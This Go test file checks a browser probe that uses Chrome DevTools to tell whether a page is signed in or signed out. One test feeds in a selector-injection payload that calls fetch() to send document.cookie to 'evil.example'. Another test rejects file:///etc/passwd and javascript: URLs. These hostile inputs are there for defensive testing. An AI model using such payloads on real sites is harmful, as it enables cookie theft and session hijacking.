package guestbrowser

import (
	"bufio"
	"context"
	"encoding/json"
	"errors"
	"net"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"
)

// validProbe is a probe the grammar takes.
func validProbe() Probe {
	return Probe{URL: "https://example.com/account", SignedIn: "#account-menu", SignedOut: "form#login",
		Within: 30 * time.Second}
}

// readings is a page read in order, its last reading repeated once they run out.
type readings struct {
	mu   sync.Mutex
	list []probeReading
	at   int
}

func (r *readings) next(string) string {
	r.mu.Lock()
	defer r.mu.Unlock()

	reading := r.list[min(r.at, len(r.list)-1)]
	r.at++

	value, err := json.Marshal(reading)
	if err != nil {
		panic(err)
	}

	return `{"result":{"value":` + string(value) + `}}`
}

// probeCaller is a browser whose new page reads as list, in order.
func probeCaller(list ...probeReading) *fakeCaller {
	r := &readings{list: list}

	return &fakeCaller{
		fail: map[string]error{},
		results: map[string]func(string) string{
			"Target.createTarget":      func(string) string { return `{"targetId":"T1"}` },
			"Page.getFrameTree":        func(string) string { return `{"frameTree":{"frame":{"id":"F1"}}}` },
			"Page.createIsolatedWorld": func(string) string { return `{"executionContextId":7}` },
			"Runtime.evaluate":         r.next,
		},
	}
}

func sessionOf(context.Context, string) (string, error) { return "S1", nil }

var (
	blank     = probeReading{Loaded: true, Protocol: "about:"}
	loading   = probeReading{Loaded: false, Protocol: "https:", In: true}
	signedIn  = probeReading{Loaded: true, Protocol: "https:", In: true}
	signedOut = probeReading{Loaded: true, Protocol: "https:", Out: true}
	both      = probeReading{Loaded: true, Protocol: "https:", In: true, Out: true}
	neither   = probeReading{Loaded: true, Protocol: "https:"}
)

// A PROBE ANSWERS SIGNED IN OR SIGNED OUT ONLY ON A READING THAT SAYS SO, and unknown,
// with its reason, on anything else, however long it waited: a page that never loaded,
// one Chrome could not load, a selector the page refused, and one where both or neither
// matched to the end. A blank page or one still loading decides nothing.
func TestAProbeAnswersOnlyOnPositiveEvidence(t *testing.T) {
	t.Parallel()

	for name, tc := range map[string]struct {
		list []probeReading
		want ProbeAnswer
	}{
		"signed in once loaded":          {[]probeReading{blank, loading, signedIn}, ProbeAnswer{Result: ProbeSignedIn}},
		"signed out after a redirect":    {[]probeReading{blank, signedOut}, ProbeAnswer{Result: ProbeSignedOut}},
		"both, then signed in":           {[]probeReading{both, signedIn}, ProbeAnswer{Result: ProbeSignedIn}},
		"both to the end":                {[]probeReading{both}, ProbeAnswer{Result: ProbeUnknown, Reason: ProbeBoth}},
		"neither to the end":             {[]probeReading{neither}, ProbeAnswer{Result: ProbeUnknown, Reason: ProbeNeither}},
		"never an http page":             {[]probeReading{blank}, ProbeAnswer{Result: ProbeUnknown, Reason: ProbeNotLoaded}},
		"never loaded":                   {[]probeReading{loading}, ProbeAnswer{Result: ProbeUnknown, Reason: ProbeNotLoaded}},
		"Chrome's error page":            {[]probeReading{blank, {Loaded: true, Protocol: "chrome-error:"}}, ProbeAnswer{Result: ProbeUnknown, Reason: ProbeNavigationFailed}},
		"a selector the page refused":    {[]probeReading{{Loaded: true, Protocol: "https:", Refused: true}}, ProbeAnswer{Result: ProbeUnknown, Reason: ProbeInvalidSelector}},
		"neither, then signed out later": {[]probeReading{neither, neither, signedOut}, ProbeAnswer{Result: ProbeSignedOut}},
		// A MOMENT DECIDES NOTHING: a sign-in link a page shows before its script finds the
		// account, and an account shell before a redirect to the sign-in form.
		"a sign-in link, then the account": {[]probeReading{signedOut, signedOut, signedOut, signedIn},
			ProbeAnswer{Result: ProbeSignedIn}},
		"an account shell, then the form": {[]probeReading{signedIn, signedIn, neither, signedOut},
			ProbeAnswer{Result: ProbeSignedOut}},
		"flickering to the end": {flicker(), ProbeAnswer{Result: ProbeUnknown, Reason: ProbeNotLoaded}},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			synctest.Test(t, func(t *testing.T) {
				c := probeCaller(tc.list...)

				got := runProbe(t.Context(), c, sessionOf, validProbe())
				if got != tc.want {
					t.Fatalf("the probe answered %+v, want %+v", got, tc.want)
				}

				if !got.valid() {
					t.Errorf("the probe's answer %+v is not one a probe gives", got)
				}

				// THE PAGE IS CLOSED, whatever was answered.
				if !sentMethod(c, "Target.closeTarget") {
					t.Errorf("the probe left its page open: %v", c.calls)
				}
			})
		})
	}
}

// flicker is a page whose reading changes every time, past any probe's bound.
func flicker() []probeReading {
	list := make([]probeReading, 0, 400)
	for i := range 400 {
		list = append(list, []probeReading{signedIn, signedOut}[i%2])
	}

	return list
}

// sentMethod says c was sent method.
func sentMethod(c *fakeCaller, method string) bool {
	c.mu.Lock()
	defer c.mu.Unlock()

	for _, call := range c.calls {
		if call.method == method {
			return true
		}
	}

	return false
}

// A PAGE THAT CANNOT BE OPENED, or whose session never comes, is unknown and never a
// sign-out.
func TestAProbeWhosePageNeverOpensIsUnknown(t *testing.T) {
	t.Parallel()

	failed := probeCaller(signedOut)
	failed.fail["Target.createTarget"] = errors.New("refused")

	if got := runProbe(t.Context(), failed, sessionOf, validProbe()); got != (ProbeAnswer{Result: ProbeUnknown,
		Reason: ProbeNotLoaded}) {
		t.Errorf("a page that could not be made answered %+v", got)
	}

	noSession := func(context.Context, string) (string, error) { return "", context.DeadlineExceeded }

	if got := runProbe(t.Context(), probeCaller(signedOut), noSession, validProbe()); got != (ProbeAnswer{
		Result: ProbeUnknown, Reason: ProbeNotLoaded}) {
		t.Errorf("a page whose session never came answered %+v", got)
	}
}

// A SELECTOR IS DATA, NEVER CODE: whatever it holds reaches querySelector as one JSON
// string literal, so a selector that tries to close the call and run script is only a
// selector that matches nothing.
func TestAProbesSelectorsAreQuotedNeverSpliced(t *testing.T) {
	t.Parallel()

	p := validProbe()
	p.SignedIn = `"); fetch("https://evil.example/" + document.cookie); ("`

	c := probeCaller(signedOut)
	runProbe(t.Context(), c, sessionOf, p)

	c.mu.Lock()
	defer c.mu.Unlock()

	var expr string

	for _, call := range c.calls {
		if call.method == "Runtime.evaluate" {
			params, ok := call.params.(map[string]any)
			if !ok {
				t.Fatalf("evaluate's params are %T", call.params)
			}

			if e, ok := params["expression"].(string); ok {
				expr = e
			}
		}
	}

	quoted, err := json.Marshal(p.SignedIn)
	if err != nil {
		t.Fatal(err)
	}

	if !strings.Contains(expr, "document.querySelector("+string(quoted)+")") {
		t.Fatalf("the selector did not reach querySelector as one JSON string literal:\n%s", expr)
	}

	if strings.Contains(expr, "querySelector(\"\"); fetch(") {
		t.Errorf("the selector closed querySelector's call:\n%s", expr)
	}
}

// THE PROBE'S GRAMMAR: an absolute http or https URL with a host and no credentials, two
// different printable selectors, and a bound of a second to two minutes.
func TestCheckProbeHoldsAProbeToItsGrammar(t *testing.T) {
	t.Parallel()

	if err := CheckProbe(validProbe()); err != nil {
		t.Fatalf("a valid probe was refused: %v", err)
	}

	http := validProbe()
	http.URL = "http://127.0.0.1:8080/me"

	if err := CheckProbe(http); err != nil {
		t.Errorf("an http probe of a loopback page was refused: %v", err)
	}

	for name, mutate := range map[string]func(*Probe){
		"no URL":                func(p *Probe) { p.URL = "" },
		"a relative URL":        func(p *Probe) { p.URL = "/account" },
		"another scheme":        func(p *Probe) { p.URL = "file:///etc/passwd" },
		"a javascript URL":      func(p *Probe) { p.URL = "javascript:alert(1)" },
		"credentials":           func(p *Probe) { p.URL = "https://user:pass@example.com/" },
		"no host":               func(p *Probe) { p.URL = "https:///account" },
		"a space":               func(p *Probe) { p.URL = "https://example.com/a b" },
		"too long a URL":        func(p *Probe) { p.URL = "https://example.com/" + strings.Repeat("a", MaxProbeURL) },
		"no signed_in":          func(p *Probe) { p.SignedIn = "" },
		"no signed_out":         func(p *Probe) { p.SignedOut = "" },
		"a control character":   func(p *Probe) { p.SignedIn = "#a\x00" },
		"not UTF-8":             func(p *Probe) { p.SignedOut = "#\xff" },
		"too long a selector":   func(p *Probe) { p.SignedIn = strings.Repeat("a", MaxProbeSelector+1) },
		"the same two":          func(p *Probe) { p.SignedOut = p.SignedIn },
		"too short a bound":     func(p *Probe) { p.Within = time.Millisecond },
		"too long a bound":      func(p *Probe) { p.Within = MaxProbeWithin + time.Second },
		"a replacement charact": func(p *Probe) { p.SignedIn = "#�" },
	} {
		p := validProbe()
		mutate(&p)

		if err := CheckProbe(p); !errors.Is(err, ErrProbeInvalid) {
			t.Errorf("%s: CheckProbe = %v, want ErrProbeInvalid", name, err)
		}
	}
}

// THE TWO HALVES SPEAK THE PROBE: the node's request carries the launch, the URL, the two
// selectors and the bound, and the engine's answer comes back as it gave it.
func TestTheNodesProbeReachesTheEngineAndItsAnswerComesBack(t *testing.T) {
	t.Parallel()

	f := &fakeBrowsers{probed: ProbeAnswer{Result: ProbeSignedOut}}
	p := validProbe()

	got, err := ProbeOn(t.Context(), answering(t, f), testLaunch, p)
	if err != nil || got != (ProbeAnswer{Result: ProbeSignedOut}) {
		t.Fatalf("ProbeOn = %+v, %v", got, err)
	}

	if len(f.probes) != 1 || f.probes[0] != p || f.probedOf[0] != testLaunch {
		t.Fatalf("the engine was asked %+v of %v, want %+v of %s", f.probes, f.probedOf, p, testLaunch)
	}

	unknown := &fakeBrowsers{probed: ProbeAnswer{Result: ProbeUnknown, Reason: ProbeNeither}}
	if got, err := ProbeOn(t.Context(), answering(t, unknown), testLaunch, p); err != nil ||
		got != (ProbeAnswer{Result: ProbeUnknown, Reason: ProbeNeither}) {
		t.Errorf("an unknown answer came back as %+v, %v", got, err)
	}

	// AN ANSWER THE ENGINE ITSELF COULD NOT HAVE GIVEN is refused as internal, never
	// carried.
	bad := &fakeBrowsers{probed: ProbeAnswer{Result: ProbeSignedIn, Reason: ProbeBoth}}
	if _, err := ProbeOn(t.Context(), answering(t, bad), testLaunch, p); !errors.Is(err, ErrInternal) {
		t.Errorf("an answer no probe gives = %v, want ErrInternal", err)
	}

	notRunning := &fakeBrowsers{probeErr: ErrNotRunning}
	if _, err := ProbeOn(t.Context(), answering(t, notRunning), testLaunch, p); !errors.Is(err, ErrNotRunning) {
		t.Errorf("a probe of a launch that does not run = %v, want ErrNotRunning", err)
	}

	// A PROBE THE NODE'S OWN GRAMMAR REFUSES IS NEVER SENT.
	invalid := p
	invalid.URL = "ftp://example.com/"

	if _, err := ProbeOn(t.Context(), answering(t, f), testLaunch, invalid); !errors.Is(err, ErrRequestInvalid) ||
		len(f.probes) != 1 {
		t.Errorf("an invalid probe = %v and reached the engine %d times", err, len(f.probes))
	}
}

// pipe is a connection's two ends, both closed when the test ends.
func pipe(t *testing.T) (node, guest net.Conn) {
	t.Helper()

	node, guest = net.Pipe()

	t.Cleanup(func() {
		_ = node.Close()
		_ = guest.Close()
	})

	return node, guest
}

// AN ENGINE OLDER THAN THE PROBE refuses its fields (its decoding is strict), and the node
// answers that the engine is too old: a probe not offered, never a sign-out.
func TestAnEngineOlderThanTheProbeIsTooOld(t *testing.T) {
	t.Parallel()

	node, guest := pipe(t)

	go func() {
		defer guest.Close()

		// AN ENGINE OLDER THAN THE PROBE reads the request and refuses it as malformed.
		if _, err := bufio.NewReader(guest).ReadString('\n'); err != nil {
			return
		}

		if _, err := guest.Write([]byte(`{"ok":false,"error":"request_invalid"}` + "\n")); err != nil {
			return
		}
	}()

	if _, err := ProbeOn(t.Context(), node, testLaunch, validProbe()); !errors.Is(err, ErrEngineTooOld) {
		t.Errorf("an older engine's refusal = %v, want ErrEngineTooOld", err)
	}
}

// A PROBE'S FIELDS ON ANY OTHER OPERATION ARE REFUSED, so a status, a start or a stop never
// carries one it ignores.
func TestAProbesFieldsOnAnotherOperationAreRefused(t *testing.T) {
	t.Parallel()

	for _, line := range []string{
		`{"op":"status","url":"https://example.com/"}`,
		`{"op":"stop","launch":"` + testLaunch + `","signed_in":"#a"}`,
		`{"op":"start","identity":{},"within":1000}`,
	} {
		f := &fakeBrowsers{report: Report{State: StateIdle}}
		conn := answering(t, f)

		if _, err := conn.Write([]byte(line + "\n")); err != nil {
			t.Fatalf("write: %v", err)
		}

		reply, err := bufio.NewReader(conn).ReadString('\n')
		if err != nil || !strings.Contains(reply, `"error":"request_invalid"`) {
			t.Errorf("%s was answered %q, %v; want request_invalid", line, reply, err)
		}

		if len(f.stops) != 0 || len(f.started) != 0 {
			t.Errorf("%s reached the engine", line)
		}
	}
}

// A PROBE READS ITS PAGE FROM A WORLD OF ITS OWN: every evaluation names the isolated world
// made on the page's main frame, so nothing the page's own script defines answers for it.
func TestAProbeReadsItsPageFromAnIsolatedWorld(t *testing.T) {
	t.Parallel()

	synctest.Test(t, func(t *testing.T) {
		c := probeCaller(signedIn)

		if got := runProbe(t.Context(), c, sessionOf, validProbe()); got != (ProbeAnswer{Result: ProbeSignedIn}) {
			t.Fatalf("the probe answered %+v", got)
		}

		c.mu.Lock()
		defer c.mu.Unlock()

		worlds, evaluations := 0, 0

		for _, call := range c.calls {
			params, ok := call.params.(map[string]any)
			if !ok {
				params = map[string]any{}
			}

			switch call.method {
			case "Page.createIsolatedWorld":
				if params["frameId"] != "F1" || params["worldName"] != probeWorld || params["grantUniveralAccess"] != false {
					t.Errorf("a world was made as %v", params)
				}

				worlds++
			case "Runtime.evaluate":
				if params["contextId"] != int64(7) {
					t.Errorf("an evaluation ran outside the probe's world: %v", params)
				}

				evaluations++
			}
		}

		if evaluations == 0 || worlds != evaluations {
			t.Errorf("%d evaluations in %d worlds, want one world for each", evaluations, worlds)
		}
	})
}
